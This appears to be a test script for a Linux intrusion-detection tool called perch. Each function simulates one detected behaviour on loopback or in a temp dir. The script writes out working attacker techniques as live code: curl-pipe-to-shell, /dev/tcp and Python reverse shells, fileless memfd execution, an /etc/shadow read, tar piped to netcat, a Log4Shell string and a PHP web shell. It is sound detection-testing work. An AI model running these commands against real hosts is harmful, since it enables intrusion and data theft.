#!/usr/bin/env bash
# Harmless simulations of the behaviours perch detects. Everything
# stays on loopback and in a temp dir that is removed on exit. Run as a
# normal user while perch runs as root in another terminal.
#
#   ./scripts/simulate.sh            # run all
#   ./scripts/simulate.sh revshell   # run one
set -u
W=$(mktemp -d /tmp/perch-sim.XXXXXX)
trap 'rm -rf "$W"' EXIT
PY=$(command -v python3 || true)

step() { printf '\n\033[1m==> %s\033[0m\n' "$*"; sleep 0.3; }

sim_tmpexec() {
	step "EXEC_FROM_TMP: run a hidden binary from /tmp and /dev/shm"
	cp /bin/true "$W/.hidden" && "$W/.hidden"
	if [ -w /dev/shm ]; then cp /bin/true /dev/shm/.sim && /dev/shm/.sim; rm -f /dev/shm/.sim; fi
}

sim_cmdline() {
	step "SUSPICIOUS_CMDLINE: download|sh, base64|sh, /dev/tcp, history evasion"
	sh -c 'curl -s -m1 http://127.0.0.1:9/x | sh' 2>/dev/null
	sh -c 'echo ZWNobyBoaQ== | base64 -d | sh'
	bash -c 'exec 3<>/dev/tcp/127.0.0.1/9' 2>/dev/null
	bash -c 'unset HISTFILE; history -c'
}

sim_revshell() {
	[ -n "$PY" ] || { echo "python3 needed"; return; }
	step "REVERSE_SHELL: python connect + dup2 + exec /bin/sh -i (loopback)"
	"$PY" - <<'EOF'
import os, socket, time
srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("127.0.0.1", 0)); srv.listen(1); port = srv.getsockname()[1]
if os.fork() == 0:
    s = socket.socket(); s.connect(("127.0.0.1", port))
    for fd in (0, 1, 2): os.dup2(s.fileno(), fd)
    os.execv("/bin/sh", ["sh", "-i"])
c, _ = srv.accept(); time.sleep(0.5); c.sendall(b"id\nexit\n"); time.sleep(0.3); c.close(); os.wait()
EOF
}

sim_fileless() {
	[ -n "$PY" ] || return
	step "FILELESS_EXEC: memfd_create + execve(/proc/self/fd/N)"
	"$PY" - <<'EOF'
import os
fd = os.memfd_create("payload", 0)
os.write(fd, open("/bin/true", "rb").read())
if os.fork() == 0:
    os.execv(f"/proc/self/fd/{fd}", ["payload"])
os.wait()
EOF
}

sim_webshell() {
	step "SERVER_SPAWNED_SHELL: a process named nginx spawns sh"
	cp /bin/bash "$W/nginx"
	"$W/nginx" -c 'sh -c "id >/dev/null"; true'
}

sim_exposedshell() {
	step "EXPOSED_APP_SHELL: a program with an open port on loopback leads to a shell, three processes down"
	"$PY" -c 'import socket, subprocess, sys
s = socket.socket(); s.bind(("127.0.0.1", 0)); s.listen()
subprocess.run([sys.executable, "-c", "import subprocess; subprocess.run([\"timeout\", \"5\", \"sh\", \"-c\", \"id >/dev/null; true\"])"])'
}

sim_creds() {
	step "CREDENTIAL_ACCESS: read /etc/shadow (attempt is enough)"
	cat /etc/shadow >/dev/null 2>&1
}

sim_persist() {
	step "PERSISTENCE_WRITE: open ~/.bashrc for append (writes nothing)"
	sh -c ": >> \"$HOME/.bashrc\""
}

sim_discovery() {
	step "DISCOVERY_BURST: whoami id uname hostname ps env from one shell"
	sh -c 'whoami; id; uname -a; hostname; ps aux; env; getent passwd root' >/dev/null 2>&1
}

sim_portscan() {
	[ -n "$PY" ] || return
	step "PORT_SCAN: connect to 60 loopback ports"
	"$PY" - <<'EOF'
import socket
for p in range(20000, 20060):
    s = socket.socket(); s.settimeout(0.05)
    try: s.connect(("127.0.0.1", p))
    except OSError: pass
    s.close()
EOF
}

sim_setuid() {
	[ -n "$PY" ] || return
	step "SETUID_ROOT_ATTEMPT / PTRACE_INJECTION / KERNEL_MODULE (all fail with EPERM)"
	sleep 5 & victim=$!
	"$PY" - "$victim" <<'EOF'
import ctypes, os, sys
libc = ctypes.CDLL(None, use_errno=True)
try: os.setuid(0)
except PermissionError: pass
libc.ptrace(16, int(sys.argv[1]), 0, 0)          # PTRACE_ATTACH
libc.syscall(313, -1, b"", 0)                    # finit_module(-1, "", 0)
EOF
	kill "$victim" 2>/dev/null
}

sim_listener() {
	[ -n "$PY" ] || return
	step "SUSPICIOUS_LISTENER: python -m http.server on loopback"
	"$PY" -m http.server --bind 127.0.0.1 0 >/dev/null 2>&1 & pid=$!
	sleep 1; kill $pid 2>/dev/null
}

sim_flood() {
	[ -n "$PY" ] || return
	step "SYSCALL_FLOOD: tight getppid() loop for ~6s"
	"$PY" -c 'import os,time
t=time.time()
while time.time()-t<6: os.getppid()'
}

# Not in the default set: needs sudo to create a setuid binary.
sim_privesc() {
	step "PRIVESC_EXEC: run a setuid-root copy of id(1) as a normal user"
	sudo install -o root -m 4755 /usr/bin/id "$W/suid-id" && "$W/suid-id" >/dev/null
	sudo rm -f "$W/suid-id"
}

# Not in the default set: makes a TCP connection to your DNS server.
sim_shellnet() {
	ns=$(awk '/^nameserver/ && $2 ~ /\./ {print $2; exit}' /etc/resolv.conf)
	step "SHELL_NETWORK: bash /dev/tcp connect to $ns:53"
	timeout 2 bash -c "exec 3<>/dev/tcp/$ns/53" 2>/dev/null
}

# Triggers for the example YAML rules in rules/ (run perch with -rules rules).
sim_yaml() {
	step "INTERPRETER_SCRIPT_FROM_TMP: python running /tmp script"
	[ -n "$PY" ] && { echo 'pass' > "$W/x.py"; "$PY" "$W/x.py"; }
	step "FAKE_KERNEL_THREAD: argv[0] = [kworker/0:1]"
	bash -c 'exec -a "[kworker/0:1]" sleep 0.1'
	step "CRASH_LOOP: 5 segfaulting processes"
	cp /bin/sh "$W/crashy"
	for _ in 1 2 3 4 5; do "$W/crashy" -c 'kill -SEGV $$' 2>/dev/null; done
	step "LATERAL_SSH_SWEEP: port 22 on 12 loopback addresses"
	[ -n "$PY" ] && "$PY" - <<'PYEOF'
import socket
for i in range(2, 14):
    s = socket.socket(); s.settimeout(0.05)
    try: s.connect((f"127.0.0.{i}", 22))
    except OSError: pass
    s.close()
PYEOF
	step "USERFAULTFD_UNPRIVILEGED / PROCESS_VM_WRITEV (invalid args, no effect)"
	[ -n "$PY" ] && "$PY" -c 'import ctypes; l=ctypes.CDLL(None); l.syscall(323, 0); l.syscall(311, 1, 0, 0, 0, 0, 0)'
}

# Triggers for the ATT&CK pack in rules/attack (run perch with -rules rules).
# Every command fails harmlessly or works only on files in the temp dir.
sim_attack() {
	step "SUID_BINARY_SEARCH / PRIVESC_ENUMERATION_SCRIPT"
	find "$W" -perm -4000 -type f 2>/dev/null
	printf 'true\n' > "$W/linpeas.sh"; sh "$W/linpeas.sh"
	step "EXTERNAL_IP_LOOKUP (offline: connection refused)"
	curl -s -m1 --connect-to ifconfig.me:80:127.0.0.1:9 http://ifconfig.me 2>/dev/null
	step "TIMESTOMP_TOUCH: copy /etc/hostname's timestamps onto a temp file"
	touch "$W/b"; touch -r /etc/hostname "$W/b"
	step "SENSITIVE_DATA_ARCHIVED_TO_TEMP: tar of ~/.ssh (if any) into the temp dir"
	tar czf "$W/x.tgz" -C / etc/hostname /etc/ssh 2>/dev/null
	step "SSH_PORT_FORWARD_TUNNEL: ssh -R to a closed loopback port"
	timeout 2 ssh -o BatchMode=yes -o ConnectTimeout=1 -N -R 8080:localhost:22 nobody@127.0.0.1 -p 9 2>/dev/null
	step "DATA_PIPED_TO_NETCAT: tar | nc to a closed loopback port"
	command -v nc >/dev/null && sh -c "tar cf - /etc/hostname 2>/dev/null | nc -w1 127.0.0.1 9" 2>/dev/null
	step "CRYPTOMINER_EXECUTED: stratum URL on a harmless command"
	sh -c 'true -o stratum+tcp://127.0.0.1:3333 --donate-level 1' 2>/dev/null
	step "JAVA_JNDI_EXPLOIT_PATTERN: Log4Shell string in a command line"
	sh -c 'true "${jndi:ldap://127.0.0.1/a}"' 2>/dev/null
	step "OBFUSCATED_COMMAND, DEBUGGER_CHECK, FAKE_BROWSER_IDENTITY"
	sh -c "who''am''i" >/dev/null
	sh -c 'grep TracerPid /proc/self/status' >/dev/null
	curl -s -m1 -A 'Mozilla/5.0' http://127.0.0.1:9/ 2>/dev/null
	step "RENAMED_UTILITY, DISGUISED_FILE_TYPE_EXECUTED: copies of bash and true"
	cp /bin/bash "$W/updater" && "$W/updater" -c true
	cp /bin/true "$W/photo.jpg" && "$W/photo.jpg"
	step "MASQUERADE_ARGV0: a temp binary calling itself sshd"
	cp /bin/sleep "$W/x" && bash -c "exec -a sshd \"$W/x\" 0.1"
}

# YARA_MATCH (+ kill with -respond kill -kill-on YARA_MATCH): needs -yara rules/yara on a
# -tags yara build. The script exits before reaching the payload line.
sim_yara() {
	step "YARA_MATCH: execute a script that contains a reverse-shell one-liner"
	printf '#!/bin/sh\nexit 0\nbash -i >& /dev/tcp/127.0.0.1/4444 0>&1\n' > "$W/rs.sh"
	chmod +x "$W/rs.sh" && "$W/rs.sh"
	[ -n "$PY" ] || return
	step "YARA_MATCH:PERCH_Tool_Hydra: a harmless script that contains Hydra's browser identification"
	printf 'ua = "Mozilla/4.0 (Hydra)"\n' > "$W/report.py"; "$PY" "$W/report.py"
}

# YARA_MATCH:PERCH_PHP_Webshell: needs a web folder you may write to, for example
# perch run ... -web-paths /tmp/perch-web. The page is only written, never run.
sim_webfile() {
	local dir=${PERCH_WEB:-/tmp/perch-web}
	step "YARA_MATCH: write a PHP web shell to $dir (start perch with -web-paths $dir)"
	mkdir -p "$dir/uploads"
	printf '<?php /* perch test */ system($_GET["c"]); ?>\n' > "$dir/uploads/photo.jpg"
	echo "waiting 5 s for the scan"; sleep 5
	rm -f "$dir/uploads/photo.jpg"; rmdir "$dir/uploads" "$dir" 2>/dev/null
}

all="tmpexec cmdline revshell fileless webshell exposedshell creds persist discovery portscan setuid listener flood"
for s in ${@:-$all}; do "sim_$s"; done
echo; echo "done"
